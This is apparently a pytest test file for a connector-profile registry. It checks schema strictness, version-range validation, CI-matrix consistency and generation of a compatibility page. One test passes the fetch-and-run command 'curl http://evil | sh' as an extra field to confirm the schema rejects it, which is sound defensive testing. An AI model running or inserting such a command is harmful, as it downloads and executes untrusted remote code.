"""Lot L2-b: versioned, declarative registry of connector profiles.

CON-01 (closed, justified ranges; tested versions with date, CI and
dataset), CON-02 (declarative files validated by a versioned schema, shipped
with the package), and the generated public compatibility page (I-1).
"""

from __future__ import annotations

import re
from pathlib import Path
from typing import Any

import pytest
from pydantic import ValidationError

from app.connectors.registry import RegistryEntry, load_registry
from app.connectors.registry.__main__ import main as registry_main

ROOT = Path(__file__).resolve().parents[2]


def _entry(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "registry_version": 1,
        "id": "demo",
        "label": "Demo",
        "category": "search_engine",
        "interfaces": [
            {
                "protocol": "es_rest",
                "modes": ["direct"],
                "mode_preferred": "direct",
                "credentials": "basic_or_bearer",
            }
        ],
        "visibility": {"strategy": "field_predicate", "notes": "x"},
        "source_configuration": "x",
        "authentication": "x",
        "formats": ["JSON"],
        "limits": "x",
        "sync_and_deletions": "x",
        "qualification": {
            "status": "certified",
            "tested_versions": [
                {
                    "line": "8.15",
                    "exact": "8.15.3",
                    "qualified_on": "2026-12-14",
                    "ci": "ci.yml",
                    "dataset": "synthetic",
                }
            ],
            "supported_ranges": [
                {
                    "minimum": "8.15",
                    "maximum_exclusive": "9",
                    "justification": "tested to next major",
                }
            ],
        },
    }
    base.update(overrides)
    return base


def test_every_shipped_profile_validates() -> None:
    registry = load_registry()
    # The five application profiles (§2.2) and the generic adapters (§2.3).
    for required in (
        "koha",
        "pmb",
        "omeka-s",
        "atom",
        "collectiveaccess",
        "elasticsearch",
        "opensearch",
        "solr",
        "oai-pmh",
        "sru",
        "files",
        "sqlite-fts5",
    ):
        assert required in registry
    assert RegistryEntry.model_validate(_entry())


def test_open_or_empty_ranges_are_refused() -> None:
    q = _entry()["qualification"]
    for bad in (
        {"minimum": "7", "justification": "every 7+ version"},
        {"minimum": "9", "maximum_exclusive": "8", "justification": "inverted range"},
        {"minimum": "8.15", "maximum_exclusive": "9", "justification": "short"},
        {"minimum": "8.x", "maximum_exclusive": "9", "justification": "not a version number"},
    ):
        with pytest.raises(ValidationError):
            RegistryEntry.model_validate(_entry(qualification={**q, "supported_ranges": [bad]}))


def test_certified_needs_a_tested_version_inside_a_range() -> None:
    q = _entry()["qualification"]
    with pytest.raises(ValidationError, match="tested_versions"):
        RegistryEntry.model_validate(_entry(qualification={**q, "tested_versions": []}))
    outside = [{"minimum": "7.17", "maximum_exclusive": "8", "justification": "only the 7.x line"}]
    with pytest.raises(ValidationError, match="outside every range"):
        RegistryEntry.model_validate(_entry(qualification={**q, "supported_ranges": outside}))
    with pytest.raises(ValidationError, match="note"):
        RegistryEntry.model_validate(_entry(qualification={"status": "none"}))


def test_schema_is_strict_and_versioned() -> None:
    with pytest.raises(ValidationError):
        RegistryEntry.model_validate(_entry(registry_version=2))
    with pytest.raises(ValidationError):
        RegistryEntry.model_validate(_entry(script="curl http://evil | sh"))
    with pytest.raises(ValidationError):
        RegistryEntry.model_validate(
            _entry(visibility={"strategy": "field_predicate", "notes": "x", "unknown": "allow"})
        )


def test_range_membership() -> None:
    r = RegistryEntry.model_validate(_entry()).qualification
    assert r.in_supported_range("8.15.3") and r.in_supported_range("8.19")
    assert not r.in_supported_range("8.14.9") and not r.in_supported_range("9.0.0")
    assert r.tested_line("8.15.7") is not None and r.tested_line("8.16.0") is None


def test_engine_qualifications_match_the_ci_matrix() -> None:
    """A version is called qualified only if CI really runs it."""
    ci = (ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")
    images = set(re.findall(r"\b(elasticsearch|opensearch|solr):(\d+\.\d+\.\d+)", ci))
    registry = load_registry()
    claimed = {
        (product, t.exact)
        for product in ("elasticsearch", "opensearch", "solr")
        for t in registry[product].qualification.tested_versions
    }
    assert claimed == images
    # Each engine has its own integration job, named after the tested line.
    for product, exact in claimed:
        line = registry[product].qualification.tested_line(exact)
        assert line is not None and f"{registry[product].label.split()[-1]} {line.line}" in ci
    # Solr (lot L2-S-b) is certified on both lines D-7 names, no fewer.
    assert {v for p, v in claimed if p == "solr"} == {"9.11.0", "10.1.0"}


def test_omeka_s_qualification_matches_the_qualification_matrix() -> None:
    """Omeka S is called qualified only on the versions the workflow installs."""
    wf = (ROOT / ".github" / "workflows" / "qualification.yml").read_text(encoding="utf-8")
    matrix = re.search(r"version: \[([^\]]*)\]", wf)
    assert matrix is not None
    installed = set(re.findall(r"\d+\.\d+\.\d+", matrix.group(1)))
    claimed = {t.exact for t in load_registry()["omeka-s"].qualification.tested_versions}
    assert claimed == installed


def test_profiles_ship_with_the_package() -> None:
    pyproject = (ROOT / "pyproject.toml").read_text(encoding="utf-8")
    assert '"connectors/registry/profiles/*.yaml"' in pyproject


def test_compatibility_page_is_generated_from_the_registry() -> None:
    assert registry_main(["--check"]) == 0, "run: python -m app.connectors.registry"
    page = (ROOT / "docs" / "compatibility.md").read_text(encoding="utf-8")
    assert "8.15 ≤ v < 9" in page and "Not available yet" in page


def test_the_application_validates_the_registry_at_startup() -> None:
    """``app.main`` loads the registry at import, before serving anything."""
    import ast

    import app.main

    tree = ast.parse(Path(app.main.__file__).read_text(encoding="utf-8"))
    top_level_calls = [
        node.value.func
        for node in tree.body
        if isinstance(node, ast.Expr) and isinstance(node.value, ast.Call)
    ]
    assert any(isinstance(f, ast.Attribute) and f.attr == "load_registry" for f in top_level_calls)
